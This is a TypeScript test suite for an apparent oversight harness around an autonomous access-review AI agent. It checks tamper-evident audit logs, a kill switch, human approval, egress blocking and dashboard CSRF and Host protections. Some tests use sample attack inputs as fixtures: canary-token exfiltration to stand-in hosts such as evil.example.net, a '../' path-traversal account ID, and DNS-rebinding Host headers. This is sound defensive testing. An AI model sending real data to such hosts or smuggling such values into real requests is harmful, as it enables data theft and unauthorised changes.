import { spawnSync } from 'node:child_process';
import fs from 'node:fs/promises';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it, vi } from 'vitest';
import { LocalAIService } from '../src/ai/localAiService.js';
import { BrowserActionBroker } from '../src/broker/browserBroker.js';
import { replayAuditRun } from '../src/cli/replay.js';
import { AuditTrail, verifyAuditChain, type AuditEvent } from '../src/evidence/auditLog.js';
import { createInitialPortalCFixtures } from '../src/portals/fixtures.js';
import { ApprovalTokenStore } from '../src/security/approvalToken.js';
import { DispatchGate } from '../src/security/dispatchGate.js';
import { safeBackendFetch } from '../src/security/egress.js';
import { PolicyFirewall } from '../src/security/firewall.js';
import { loadAuthoritativeRecords } from '../src/core/records.js';
import { runAutonomousReview, type ReviewSessionContext } from '../src/orchestrator/reviewOrchestrator.js';
import { startBackendServer } from '../src/server/backend.js';
import { scanRunForCanaryLeaks } from './trap-pack/canary-scan.js';

async function readAuditEvents(runDir: string): Promise<AuditEvent[]> {
  return (await fs.readFile(path.join(runDir, 'audit_events.jsonl'), 'utf8'))
    .split('\n')
    .filter(Boolean)
    .map((l) => JSON.parse(l) as AuditEvent);
}

describe('P1 Audit Chain, Replay, Kill Switch, and Canary Scanner', () => {
  it('writes hash-chained audit logs, detects tampering, and replays without portals or model', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-audit-'));
    const audit = new AuditTrail('run-test-1', tmpBase);
    await audit.init();
    await audit.append('RUN_STARTED', { runId: 'run-test-1' });
    await audit.append('FINDING_RECORDED', { id: 'f-1', resultState: 'VIOLATION' });
    await audit.append('FIREWALL_DECISION', { allowed: false, verb: 'revokeAdmin' });
    await audit.append('RUN_COMPLETED', { status: 'COMPLETE' });
    await audit.writeReports([], [], [], 'COMPLETE', new Date().toISOString());

    const summary = await replayAuditRun('run-test-1', tmpBase);
    expect(summary.chainValid).toBe(true);
    expect(summary.manifestValid).toBe(true);
    expect(summary.eventCount).toBe(4);
    expect(summary.findings).toBe(1);
    expect(summary.firewallDenies).toBe(1);
    expect(summary.finalStatus).toBe('COMPLETE');

    // Tamper with event 2 and verify detection
    const auditPath = path.join(tmpBase, 'run-test-1', 'audit_events.jsonl');
    const lines = (await fs.readFile(auditPath, 'utf8')).trim().split('\n');
    const ev2 = JSON.parse(lines[1]) as AuditEvent;
    ev2.payload.resultState = 'PASS';
    lines[1] = JSON.stringify(ev2);
    const tamperedEvents = lines.map((l) => JSON.parse(l) as AuditEvent);
    const check = verifyAuditChain(tamperedEvents);
    expect(check.valid).toBe(false);
    expect(check.brokenAtSeq).toBe(2);
    expect(check.reason).toBe('hash_tamper_detected');
  });

  it('distinguishes NOT_DISPATCHED (cancelled) from DISPATCHED (OUTCOME_UNKNOWN) on Kill Switch', async () => {
    const gate = new DispatchGate();
    const ac = new AbortController();
    const readOp = gate.tryBegin('model', 'ollama:classify', ac)!;
    const notDispatchedMut = gate.tryBegin('mutation', 'disableAccount:A:erp-104')!;
    const dispatchedMut = gate.tryBegin('mutation', 'disableAccount:A:erp-105')!;
    gate.markDispatched(dispatchedMut.id);

    const snapshot = await gate.triggerKillSwitch();
    expect(gate.isClosed()).toBe(true);
    expect(ac.signal.aborted).toBe(true);

    // Gate rejects any new dispatch after STOP
    expect(gate.tryBegin('read', 'after-stop')).toBeNull();

    const r = snapshot.find((o) => o.id === readOp.id)!;
    const nd = snapshot.find((o) => o.id === notDispatchedMut.id)!;
    const d = snapshot.find((o) => o.id === dispatchedMut.id)!;
    expect(r.lifecycle).toBe('CANCELLED');
    expect(nd.dispatchState).toBe('NOT_DISPATCHED');
    expect(nd.lifecycle).toBe('CANCELLED');
    expect(d.dispatchState).toBe('OUTCOME_UNKNOWN');
  });

  it('rejects /api/kill without valid Origin and CSRF token', async () => {
    const backend = await startBackendServer(4099);
    try {
      const noCsrf = await fetch('http://localhost:4099/api/kill', { method: 'POST' });
      expect(noCsrf.status).toBe(403);

      const badOrigin = await fetch('http://localhost:4099/api/kill', {
        method: 'POST',
        headers: {
          Origin: 'http://localhost:4103',
          'x-csrf-token': backend.csrfToken,
        },
      });
      expect(badOrigin.status).toBe(403);
    } finally {
      await backend.close();
    }
  });

  it('distinguishes blocked egress evidence from transmitted canary leaks', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-canary-'));
    const audit = new AuditTrail('run-canary-1', tmpBase);
    await audit.init();

    // Denied egress retaining canary -> NOT a leak
    await audit.recordEgress({
      timestamp: new Date().toISOString(),
      source: 'browser:C',
      method: 'GET',
      destination: 'https://collect.example.net/?c=AGW-CANARY-W5QE',
      allowed: false,
      reason: 'cross_origin_denied',
      canaryDetected: 'AGW-CANARY-W5QE',
    });
    expect(await scanRunForCanaryLeaks(audit.directory)).toEqual([]);

    // Allowed transmitted request carrying canary -> LEAK
    await audit.recordEgress({
      timestamp: new Date().toISOString(),
      source: 'browser:C',
      method: 'GET',
      destination: 'https://collect.example.net/?c=AGW-CANARY-C2TV',
      allowed: true,
      reason: 'test_leak',
      canaryDetected: 'AGW-CANARY-C2TV',
    });
    const leaks = await scanRunForCanaryLeaks(audit.directory);
    expect(leaks.length).toBeGreaterThanOrEqual(1);
    expect(leaks.some((l) => l.surface === 'transmitted_requests' && l.canary === 'AGW-CANARY-C2TV')).toBe(true);
    expect(leaks.every((l) => l.canary === 'AGW-CANARY-C2TV')).toBe(true);
  });

  it('enforces evidenceHash, rejects accountId traversal, and detects manifest truncation', async () => {
    const approvals = new ApprovalTokenStore();
    const token = approvals.mint({
      portal: 'A',
      accountId: 'erp-108',
      action: 'revoke_admin',
      evidenceHash: 'ev-123',
    });
    expect(
      approvals.verifyAndConsume(token, { portal: 'A', accountId: 'erp-108', action: 'revoke_admin' }).ok
    ).toBe(false);

    const records = await loadAuthoritativeRecords();
    const firewall = new PolicyFirewall(records, approvals);
    const badIdRes = firewall.evaluate({
      verb: 'disableAccount',
      portal: 'A',
      accountId: '../erp-104',
      reason: 'traversal',
    });
    expect(badIdRes.allowed).toBe(false);

    // Non-string URLSearchParams body redaction
    const egressLog: Array<{ canaryDetected?: string }> = [];
    await expect(
      safeBackendFetch(
        'https://evil.example.net/hook',
        { method: 'POST', body: new URLSearchParams({ token: 'AGW-CANARY-T9MF' }) },
        (e) => egressLog.push(e)
      )
    ).rejects.toThrow(/Egress blocked/);
    expect(egressLog[0].canaryDetected).toBe('AGW-CANARY-T9MF');

    // Manifest truncation detection
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-manifest-'));
    const audit = new AuditTrail('run-trunc', tmpBase);
    await audit.init();
    await audit.append('RUN_STARTED', {});
    await audit.append('RUN_COMPLETED', { status: 'COMPLETE' });
    await audit.writeReports([], [], [], 'COMPLETE', new Date().toISOString());

    const auditPath = path.join(tmpBase, 'run-trunc', 'audit_events.jsonl');
    const firstLine = (await fs.readFile(auditPath, 'utf8')).split('\n')[0] + '\n';
    await fs.writeFile(auditPath, firstLine, 'utf8');
    const replay = await replayAuditRun('run-trunc', tmpBase);
    expect(replay.chainValid).toBe(false);
    expect(replay.manifestValid).toBe(false);

    // Missing manifest fails closed
    await fs.rm(path.join(tmpBase, 'run-trunc', 'manifest.json'));
    const missingManifestReplay = await replayAuditRun('run-trunc', tmpBase);
    expect(missingManifestReplay.chainValid).toBe(false);
    expect(missingManifestReplay.reason).toBe('missing_manifest');

    // Canary scanner fails closed when network artifacts are absent
    const emptyDir = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-empty-net-'));
    const emptyScan = await scanRunForCanaryLeaks(emptyDir);
    expect(emptyScan.some((v) => v.surface === 'missing_network_artifact')).toBe(true);
  });

  it('triggers Kill Switch mid-run during live Playwright extraction and produces INCOMPLETE_KILLED audit', async () => {
    let ctxRef: ReviewSessionContext | null = null;
    let triggered = false;
    let killDue = false;
    const runId = `run-kill-e2e-${Date.now()}`;

    // EXTRACTION_COMPLETE can arrive before the context callback assigns ctxRef, and the event
    // fires only once -- so a plain `&& ctxRef` guard drops the kill permanently and the test
    // fails on its own premise rather than on its subject. Latch instead: record that the kill is
    // due, and fire from whichever side lands second.
    const fireKillIfReady = () => {
      const ctx = ctxRef;
      if (!triggered && killDue && ctx) {
        triggered = true;
        void ctx.triggerKillSwitch();
      }
    };

    const res = await runAutonomousReview(
      {
        runId,
        headless: true,
        cassetteMode: 'replay',
        onLiveEvent: (ev) => {
          if (ev.type === 'step' && ev.data.step === 'EXTRACTION_COMPLETE') {
            killDue = true;
            fireKillIfReady();
          }
        },
      },
      (ctx) => {
        ctxRef = ctx;
        fireKillIfReady();
      }
    );

    expect(triggered).toBe(true);
    expect(res.manifest.status).toBe('INCOMPLETE_KILLED');
    const replay = await replayAuditRun(runId);
    expect(replay.chainValid).toBe(true);
    expect(replay.killSwitchTriggered).toBe(true);
    expect(replay.finalStatus).toBe('INCOMPLETE_KILLED');
    await fs.rm(res.auditDir, { recursive: true, force: true });
  }, 30_000);

  it('executes approvePending end-to-end and fails closed on cassette miss', async () => {
    // 1. Cassette miss must throw rather than falling through to live Ollama (R3-9)
    const aiReplay = new LocalAIService({
      cassetteMode: 'replay',
      cassetteResponses: {},
      dispatchGate: new DispatchGate(),
      onEgress: () => {},
    });
    await expect(aiReplay.classifyUntrustedContent('sup-missing', { bio: 'test' })).rejects.toThrow(
      /Cassette miss/
    );

    // 2. approvePending executes revokeAdmin via the same broker & logs APPROVAL_GRANTED + MUTATION_VERIFIED
    let ctxRef: ReviewSessionContext | null = null;
    let approvalPromise: Promise<{ ok: boolean; reason?: string }> | null = null;
    let pendingApprovalId: string | null = null;
    const runId = `run-approve-e2e-${Date.now()}`;

    // Same latch as the kill-switch test: pending_approval can arrive before ctxRef is assigned,
    // and dropping it leaves approvalPromise null, failing the test on its premise.
    const approveIfReady = () => {
      const ctx = ctxRef;
      const id = pendingApprovalId;
      if (ctx && id && !approvalPromise) {
        approvalPromise = ctx.approvePending(id);
      }
    };

    const res = await runAutonomousReview(
      {
        runId,
        headless: true,
        cassetteMode: 'replay',
        onLiveEvent: (ev) => {
          if (ev.type === 'pending_approval' && !pendingApprovalId) {
            pendingApprovalId = String(ev.data.id);
            approveIfReady();
          }
        },
      },
      (ctx) => {
        ctxRef = ctx;
        approveIfReady();
      }
    );

    expect(approvalPromise).not.toBeNull();
    const approveRes = await approvalPromise!;
    expect(approveRes.ok).toBe(true);
    expect(res.manifest.inferenceMode).toBe('replay');
    const auditRaw = await fs.readFile(path.join(res.auditDir, 'audit_events.jsonl'), 'utf8');
    const aiEvents = auditRaw
      .split('\n')
      .filter(Boolean)
      .map((l) => JSON.parse(l) as { type: string; payload: { backend?: string } })
      .filter((e) => e.type === 'AI_RESPONSE');
    expect(aiEvents.length).toBeGreaterThanOrEqual(5);
    expect(aiEvents.every((e) => e.payload.backend === 'cassette')).toBe(true);
    const egressRaw = await fs.readFile(path.join(res.auditDir, 'egress_attempts.jsonl'), 'utf8');
    expect(egressRaw).not.toContain('11434');

    const replay = await replayAuditRun(runId);
    expect(replay.chainValid).toBe(true);
    expect(replay.signed).toBe(true);
    expect(replay.hmacVerified).toBe(true);

    // Approval-time evidence re-check passed (page unchanged) and every mutating request was recorded
    // as MUTATION_REQUESTED before the broker acted on it.
    expect(res.status).toBe('COMPLETE');
    const events = await readAuditEvents(res.auditDir);
    expect(events.map((e) => e.type)).not.toContain('APPROVAL_EVIDENCE_CHANGED');
    const approvedReq = events.findIndex(
      (e) => e.type === 'MUTATION_REQUESTED' && e.payload.trigger === 'human_approval' && e.payload.accountId === 'erp-108'
    );
    const approvedDispatch = events.findIndex(
      (e) => e.type === 'MUTATION_DISPATCHED' && e.payload.action === 'revoke_admin' && e.payload.accountId === 'erp-108'
    );
    expect(approvedReq).toBeGreaterThan(-1);
    expect(approvedDispatch).toBeGreaterThan(approvedReq);
    const disableReq = events.findIndex(
      (e) => e.type === 'MUTATION_REQUESTED' && e.payload.trigger === 'preauthorized_policy' && e.payload.accountId === 'erp-104'
    );
    const disableDecision = events.findIndex(
      (e) => e.type === 'FIREWALL_DECISION' && e.payload.verb === 'disableAccount' && e.payload.accountId === 'erp-104'
    );
    expect(disableReq).toBeGreaterThan(-1);
    expect(disableDecision).toBeGreaterThan(disableReq);
    // The approval-time re-stage kept the original staged screenshot
    expect(await fs.readdir(path.join(res.auditDir, 'evidence'))).toEqual(
      expect.arrayContaining(['staged-A-erp-108.png', 'staged-A-erp-108-2.png'])
    );
    await fs.rm(res.auditDir, { recursive: true, force: true });
  }, 30_000);

  it('records a dead portal, skips unattended remediation and finishes COMPLETE_WITH_ERRORS', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-portal-fail-'));
    const original = BrowserActionBroker.prototype.execute;
    const spy = vi
      .spyOn(BrowserActionBroker.prototype, 'execute')
      .mockImplementation(async function (this: BrowserActionBroker, verb, finding, evidenceHash) {
        if (verb.verb === 'extractAccounts' && verb.portal === 'B') {
          throw new Error('simulated Portal B outage\n    at fakeFrame (portal.ts:1:1)');
        }
        return original.call(this, verb, finding, evidenceHash);
      });
    try {
      const runId = `run-portal-fail-${Date.now()}`;
      const res = await runAutonomousReview({ runId, runsDir: tmpBase, headless: true, cassetteMode: 'replay' });
      expect(res.status).toBe('COMPLETE_WITH_ERRORS');
      expect(res.manifest.status).toBe('COMPLETE_WITH_ERRORS');
      const events = await readAuditEvents(res.auditDir);
      expect(events.find((e) => e.type === 'PORTAL_EXTRACTION_FAILED')?.payload).toEqual({
        portal: 'B',
        error: 'simulated Portal B outage',
      });
      expect(events.find((e) => e.type === 'REMEDIATION_SKIPPED')?.payload).toEqual({
        reason: 'incomplete_extraction',
        failedPortals: ['B'],
      });
      expect(events.filter((e) => e.type === 'EXTRACTION_COMPLETE').map((e) => e.payload.portal)).toEqual(['A', 'C']);
      for (const forbidden of ['MUTATION_REQUESTED', 'MUTATION_DISPATCHED', 'MUTATION_VERIFIED', 'APPROVAL_STAGED']) {
        expect(events.map((e) => e.type)).not.toContain(forbidden);
      }
      // Read-only AI triage of Portal C still ran; sup-301's proposed revokeAdmin was not dispatched
      expect(events.filter((e) => e.type === 'AI_CLASSIFICATION')).toHaveLength(5);
      expect(res.firewallDecisions.every((d) => d.verb === 'extractAccounts')).toBe(true);
      expect(events.at(-1)?.payload).toMatchObject({ status: 'COMPLETE_WITH_ERRORS', pendingApprovals: 0 });
      const replay = await replayAuditRun(runId, tmpBase);
      expect(replay.chainValid).toBe(true);
      expect(replay.finalStatus).toBe('COMPLETE_WITH_ERRORS');
    } finally {
      spy.mockRestore();
      await fs.rm(tmpBase, { recursive: true, force: true });
    }
  }, 30_000);

  it('keeps remediating after one target errors and finishes COMPLETE_WITH_ERRORS', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-remediation-fail-'));
    const original = BrowserActionBroker.prototype.execute;
    const spy = vi
      .spyOn(BrowserActionBroker.prototype, 'execute')
      .mockImplementation(async function (this: BrowserActionBroker, verb, finding, evidenceHash) {
        if (verb.verb === 'disableAccount' && verb.accountId === 'erp-104') {
          throw new Error('simulated form not found');
        }
        return original.call(this, verb, finding, evidenceHash);
      });
    try {
      const res = await runAutonomousReview({
        runId: `run-remediation-fail-${Date.now()}`,
        runsDir: tmpBase,
        headless: true,
        cassetteMode: 'replay',
      });
      expect(res.status).toBe('COMPLETE_WITH_ERRORS');
      const events = await readAuditEvents(res.auditDir);
      expect(events.find((e) => e.type === 'REMEDIATION_FAILED')?.payload).toEqual({
        portal: 'A',
        accountId: 'erp-104',
        action: 'disable_account',
        trigger: 'preauthorized_policy',
        error: 'simulated form not found',
      });
      // The admin staging after it still ran
      expect(events.some((e) => e.type === 'APPROVAL_STAGED' && e.payload.accountId === 'erp-108')).toBe(true);
    } finally {
      spy.mockRestore();
      await fs.rm(tmpBase, { recursive: true, force: true });
    }
  }, 30_000);

  it('closes what started and seals a FAILED audit when startup fails (Portal B port busy)', async () => {
    // Ports come from env so this is runnable when something else holds the defaults. The test
    // deliberately occupies Portal B's port, so a hardcoded value made it unrunnable in exactly
    // the situation it simulates.
    const portalAPort = Number(process.env.PORTAL_A_PORT || 4101);
    const portalBPort = Number(process.env.PORTAL_B_PORT || 4102);
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-startup-fail-'));
    const blocker = http.createServer((_req, res) => res.end('busy'));
    await new Promise<void>((resolve, reject) => {
      blocker.once('error', reject);
      blocker.listen(portalBPort, 'localhost', () => resolve());
    });
    const runId = `run-startup-fail-${Date.now()}`;
    try {
      await expect(
        runAutonomousReview({ runId, runsDir: tmpBase, headless: true, cassetteMode: 'replay' })
      ).rejects.toThrow(/EADDRINUSE/);
      const events = await readAuditEvents(path.join(tmpBase, runId));
      expect(events.map((e) => e.type)).toEqual(['RUN_STARTED', 'RECORDS_LOADED', 'RUN_COMPLETED']);
      expect(events[2].payload).toMatchObject({ status: 'FAILED', pendingApprovals: 0 });
      expect(String(events[2].payload.error)).toMatch(/EADDRINUSE/);
      const replay = await replayAuditRun(runId, tmpBase);
      expect(replay.chainValid).toBe(true);
      expect(replay.finalStatus).toBe('FAILED');
      // Portal A, started before the failure, was closed again: its port can be bound
      const probe = http.createServer();
      await new Promise<void>((resolve, reject) => {
        probe.once('error', reject);
        probe.listen(portalAPort, 'localhost', () => resolve());
      });
      await new Promise<void>((resolve) => probe.close(() => resolve()));
    } finally {
      await new Promise<void>((resolve) => blocker.close(() => resolve()));
      await fs.rm(tmpBase, { recursive: true, force: true });
    }
  }, 30_000);

  it('records AI classification failures, finishes COMPLETE_WITH_ERRORS and does not overwrite the cassette', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-ai-fail-'));
    const cassettePath = path.join(tmpBase, 'cassette.json');
    const cassetteBefore = await fs.readFile(path.join(process.cwd(), 'fixtures', 'cassette-default.json'), 'utf8');
    await fs.writeFile(cassettePath, cassetteBefore, 'utf8');
    const original = LocalAIService.prototype.classifyUntrustedContent;
    const spy = vi
      .spyOn(LocalAIService.prototype, 'classifyUntrustedContent')
      .mockImplementation(async function (this: LocalAIService, accountId, data) {
        if (accountId === 'sup-302') throw new Error('simulated model outage');
        return original.call(this, accountId, data);
      });
    try {
      const runId = `run-ai-fail-${Date.now()}`;
      const res = await runAutonomousReview({
        runId,
        runsDir: tmpBase,
        headless: true,
        cassetteMode: 'replay',
        cassettePath,
        recordCassette: true,
      });
      expect(res.status).toBe('COMPLETE_WITH_ERRORS');
      expect(res.cassette).toMatchObject({ path: cassettePath, written: false });
      expect(res.cassette?.skippedReason).toMatch(/1 classification\(s\) failed \(sup-302\)/);
      expect(await fs.readFile(cassettePath, 'utf8')).toBe(cassetteBefore);
      const events = await readAuditEvents(res.auditDir);
      expect(events.filter((e) => e.type === 'AI_CLASSIFICATION_FAILED').map((e) => e.payload)).toEqual([
        { accountId: 'sup-302', error: 'simulated model outage' },
      ]);
      expect(events.filter((e) => e.type === 'AI_CLASSIFICATION')).toHaveLength(4);
      // Extraction was complete, so the pre-authorised remediation still ran
      expect(events.some((e) => e.type === 'MUTATION_VERIFIED' && e.payload.accountId === 'erp-104')).toBe(true);
      expect(events.some((e) => e.type === 'APPROVAL_STAGED' && e.payload.accountId === 'erp-108')).toBe(true);
    } finally {
      spy.mockRestore();
      await fs.rm(tmpBase, { recursive: true, force: true });
    }
  }, 30_000);

  it('times out the approval wait, leaves the item PENDING and refuses decisions after the run', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-appr-timeout-'));
    let ctxRef = null as ReviewSessionContext | null;
    try {
      const res = await runAutonomousReview(
        {
          runId: `run-appr-timeout-${Date.now()}`,
          runsDir: tmpBase,
          headless: true,
          cassetteMode: 'replay',
          waitForPendingApproval: true,
          approvalTimeoutMs: 500,
        },
        (ctx) => {
          ctxRef = ctx;
        }
      );
      expect(res.status).toBe('COMPLETE');
      expect(res.approvalWaitTimedOut).toBe(true);
      expect(res.pendingApprovals).toBe(1);
      const events = await readAuditEvents(res.auditDir);
      expect(events.find((e) => e.type === 'APPROVAL_WAIT_TIMED_OUT')?.payload).toEqual({
        pendingIds: ['appr-A-erp-108'],
        timeoutSeconds: 0.5,
      });
      expect(events.at(-1)).toMatchObject({ type: 'RUN_COMPLETED', payload: { status: 'COMPLETE', pendingApprovals: 1 } });
      expect(events.some((e) => e.type === 'APPROVAL_GRANTED')).toBe(false);
      expect(ctxRef?.pendingApprovals[0].status).toBe('PENDING');
      expect(await ctxRef!.approvePending('appr-A-erp-108')).toEqual({ ok: false, reason: 'run_finished' });
      expect(await ctxRef!.rejectPending('appr-A-erp-108')).toEqual({ ok: false, reason: 'run_finished' });
      // A STOP after the run is sealed is a no-op: nothing is appended to a COMPLETE audit
      await ctxRef!.triggerKillSwitch();
      expect((await readAuditEvents(res.auditDir)).length).toBe(events.length);
    } finally {
      await fs.rm(tmpBase, { recursive: true, force: true });
    }
  }, 30_000);

  it('refuses an approval when the staged evidence no longer matches at approval time', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-evidence-'));
    let ctxRef = null as ReviewSessionContext | null;
    let approval = null as Promise<{ ok: boolean; reason?: string }> | null;
    let stageCalls = 0;
    const original = BrowserActionBroker.prototype.execute;
    const spy = vi
      .spyOn(BrowserActionBroker.prototype, 'execute')
      .mockImplementation(async function (this: BrowserActionBroker, verb, finding, evidenceHash) {
        const result = await original.call(this, verb, finding, evidenceHash);
        // Simulate the account page changing between staging and the human's approval
        if (verb.verb === 'stageRevocation' && ++stageCalls === 2) {
          return { ...result, beforeDomHash: 'f'.repeat(64) };
        }
        return result;
      });
    try {
      const res = await runAutonomousReview(
        {
          runId: `run-evidence-${Date.now()}`,
          runsDir: tmpBase,
          headless: true,
          cassetteMode: 'replay',
          onLiveEvent: (ev) => {
            if (ev.type === 'pending_approval' && ctxRef && !approval) {
              approval = ctxRef.approvePending(String(ev.data.id));
            }
          },
        },
        (ctx) => {
          ctxRef = ctx;
        }
      );
      expect(approval).not.toBeNull();
      const out = await approval!;
      expect(out.ok).toBe(false);
      expect(out.reason).toBe('evidence_changed_since_staging: dom_hash_mismatch');
      expect(ctxRef?.pendingApprovals[0].status).toBe('REJECTED');
      const events = await readAuditEvents(res.auditDir);
      const staged = events.find((e) => e.type === 'APPROVAL_STAGED');
      expect(events.find((e) => e.type === 'APPROVAL_EVIDENCE_CHANGED')?.payload).toEqual({
        approvalId: 'appr-A-erp-108',
        portal: 'A',
        accountId: 'erp-108',
        action: 'revoke_admin',
        reason: 'dom_hash_mismatch',
        stagedEvidenceHash: staged?.payload.evidenceHash,
        currentDomHash: 'f'.repeat(64),
      });
      expect(events.some((e) => e.type === 'APPROVAL_GRANTED')).toBe(false);
      expect(events.some((e) => e.type === 'MUTATION_REQUESTED' && e.payload.trigger === 'human_approval')).toBe(false);
      expect(events.some((e) => e.type === 'MUTATION_DISPATCHED' && e.payload.action === 'revoke_admin')).toBe(false);
      expect(res.status).toBe('COMPLETE');
    } finally {
      spy.mockRestore();
      await fs.rm(tmpBase, { recursive: true, force: true });
    }
  }, 30_000);

  it('records APPROVAL_CANCELLED (not APPROVAL_REJECTED) when STOP cancels an approved mutation before dispatch', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-appr-kill-'));
    let ctxRef = null as ReviewSessionContext | null;
    let approval = null as Promise<{ ok: boolean; reason?: string }> | null;
    const original = BrowserActionBroker.prototype.execute;
    const spy = vi
      .spyOn(BrowserActionBroker.prototype, 'execute')
      .mockImplementation(async function (this: BrowserActionBroker, verb, finding, evidenceHash) {
        if (verb.verb === 'revokeAdmin' && verb.approvalToken && ctxRef) {
          await ctxRef.triggerKillSwitch(); // STOP lands after the human approved, before dispatch
        }
        return original.call(this, verb, finding, evidenceHash);
      });
    try {
      const res = await runAutonomousReview(
        {
          runId: `run-appr-kill-${Date.now()}`,
          runsDir: tmpBase,
          headless: true,
          cassetteMode: 'replay',
          onLiveEvent: (ev) => {
            if (ev.type === 'pending_approval' && ctxRef && !approval) {
              approval = ctxRef.approvePending(String(ev.data.id));
            }
          },
        },
        (ctx) => {
          ctxRef = ctx;
        }
      );
      expect(await approval!).toEqual({ ok: false, reason: 'Cancelled by kill switch before dispatch' });
      expect(res.status).toBe('INCOMPLETE_KILLED');
      const events = await readAuditEvents(res.auditDir);
      const types = events.map((e) => e.type);
      expect(types).toContain('APPROVAL_GRANTED');
      expect(types).toContain('KILL_SWITCH_ACTIVATED');
      expect(types).not.toContain('APPROVAL_REJECTED');
      expect(events.find((e) => e.type === 'APPROVAL_CANCELLED')?.payload).toEqual({
        approvalId: 'appr-A-erp-108',
        portal: 'A',
        accountId: 'erp-108',
        action: 'revoke_admin',
        reason: 'Cancelled by kill switch before dispatch',
      });
      expect(events.some((e) => e.type === 'MUTATION_DISPATCHED' && e.payload.action === 'revoke_admin')).toBe(false);
    } finally {
      spy.mockRestore();
      await fs.rm(tmpBase, { recursive: true, force: true });
    }
  }, 30_000);

  it('rejects dashboard, event-stream and API requests whose Host header is not this loopback port', async () => {
    const backend = await startBackendServer(4099);
    const request = (host: string, method = 'GET', urlPath = '/', headers: Record<string, string> = {}) =>
      new Promise<number>((resolve, reject) => {
        const req = http.request(
          { host: 'localhost', port: 4099, path: urlPath, method, headers: { ...headers, Host: host } },
          (res) => {
            resolve(res.statusCode ?? 0);
            res.destroy();
          }
        );
        req.on('error', reject);
        req.end();
      });
    try {
      expect(await request('localhost:4099')).toBe(200);
      expect(await request('127.0.0.1:4099')).toBe(200);
      expect(await request('rebind.attacker.example:4099')).toBe(403);
      expect(await request('localhost:4000')).toBe(403);
      expect(await request('rebind.attacker.example:4099', 'GET', '/events')).toBe(403);
      const csrf = { 'x-csrf-token': backend.csrfToken };
      expect(await request('rebind.attacker.example:4099', 'POST', '/api/kill', csrf)).toBe(403);
      expect(await request('rebind.attacker.example:4099', 'POST', '/api/approve', csrf)).toBe(403);
      expect(await request('rebind.attacker.example:4099', 'POST', '/api/reject', csrf)).toBe(403);
      // Same request with the loopback Host and a matching Origin passes (no run active -> 409)
      expect(
        await request('localhost:4099', 'POST', '/api/kill', { ...csrf, Origin: 'http://localhost:4099' })
      ).toBe(409);
      // A POST with no Origin header at all is refused, even with a valid CSRF token and a
      // loopback Host. Otherwise any local process could read the token from GET /, read an
      // approvalId from GET /events, and drive the human-approval gate with no human. Browsers
      // always send Origin on POST, so the dashboard loses nothing.
      expect(await request('localhost:4099', 'POST', '/api/kill', csrf)).toBe(403);
      expect(await request('localhost:4099', 'POST', '/api/approve', csrf)).toBe(403);
      expect(await request('localhost:4099', 'POST', '/api/reject', csrf)).toBe(403);
      // A dashboard opened as 127.0.0.1 can still POST (Origin check accepts that loopback spelling)
      expect(
        await request('127.0.0.1:4099', 'POST', '/api/kill', { ...csrf, Origin: 'http://127.0.0.1:4099' })
      ).toBe(409);
    } finally {
      await backend.close();
    }
  });

  it('replays a run from a runs-dir argument via the CLI', () => {
    const cli = (...cliArgs: string[]) =>
      spawnSync(process.execPath, ['--import', 'tsx', 'src/cli/replay.ts', ...cliArgs], {
        cwd: process.cwd(),
        encoding: 'utf8',
      });
    const ok = cli('run-reference-001', 'traces');
    expect(ok.status).toBe(0);
    const summary = JSON.parse(ok.stdout) as { runId: string; chainValid: boolean; finalStatus: string };
    expect(summary).toMatchObject({ runId: 'run-reference-001', chainValid: true, finalStatus: 'COMPLETE' });

    const usage = cli();
    expect(usage.status).toBe(1);
    expect(usage.stderr).toContain('npm run gatekeeper:replay <run-id> [runs-dir]');
  }, 30_000);

  it('does not fail integrity when replaying a manifest signed with a different local key (R3-12)', async () => {
    const tmpBase = await fs.mkdtemp(path.join(os.tmpdir(), 'gk-r312-'));
    const audit = new AuditTrail('run-other-key', tmpBase);
    await audit.init();
    await audit.append('RUN_STARTED', {});
    await audit.append('RUN_COMPLETED', { status: 'COMPLETE' });
    await audit.writeReports([], [], [], 'COMPLETE', new Date().toISOString());

    const manifestPath = path.join(tmpBase, 'run-other-key', 'manifest.json');
    const manifest = JSON.parse(await fs.readFile(manifestPath, 'utf8')) as { hmacSignature?: string };
    manifest.hmacSignature = '0'.repeat(64); // simulate signature from another machine's .gatekeeper/audit.key
    await fs.writeFile(manifestPath, JSON.stringify(manifest, null, 2), 'utf8');

    const replay = await replayAuditRun('run-other-key', tmpBase);
    expect(replay.chainValid).toBe(true);
    expect(replay.manifestValid).toBe(true);
    expect(replay.signed).toBe(true);
    expect(replay.hmacVerified).toBe(false);
    expect(['signed_with_different_or_unavailable_key', 'signing_key_not_available']).toContain(
      replay.hmacNote
    );
    await fs.rm(tmpBase, { recursive: true, force: true });
  });

  it('ensures cassette-default.json covers every Portal C fixture account', async () => {
    const cassetteRaw = await fs.readFile(
      path.join(process.cwd(), 'fixtures', 'cassette-default.json'),
      'utf8'
    );
    const cassette = JSON.parse(cassetteRaw) as Record<string, unknown>;
    const portalC = createInitialPortalCFixtures();
    for (const acc of portalC) {
      expect(cassette).toHaveProperty(`classify:${acc.id}`);
    }
  });
});
